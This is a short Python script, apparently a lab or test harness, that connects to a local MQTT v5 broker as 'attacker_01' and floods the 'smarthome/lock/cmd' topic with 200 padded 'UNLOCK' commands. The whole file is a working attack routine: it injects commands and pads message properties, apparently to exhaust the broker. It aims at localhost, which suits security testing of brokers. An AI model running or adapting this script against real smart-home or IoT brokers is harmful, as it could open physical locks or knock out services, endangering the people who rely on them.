import time
import paho.mqtt.client as mqtt
from paho.mqtt.properties import Properties
from paho.mqtt.packettypes import PacketTypes

def run_attack(num_msgs=200, pad_bytes=128, port=1884):
    client = mqtt.Client(
        callback_api_version=mqtt.CallbackAPIVersion.VERSION2,
        client_id="attacker_01",
        protocol=mqtt.MQTTv5,
    )
    client.connect("127.0.0.1", port, 60)
    client.loop_start()

    props = Properties(PacketTypes.PUBLISH)
    props.UserProperty = [("pad", "X" * pad_bytes)]

    for i in range(num_msgs):
        client.publish("smarthome/lock/cmd", payload=f"UNLOCK_{i}", qos=1, properties=props)
        time.sleep(0.01)

    time.sleep(1)
    client.loop_stop()
    client.disconnect()
    print(f"Sent {num_msgs} MQTT v5 messages with {pad_bytes}B padding.")

if __name__ == "__main__":
    run_attack()
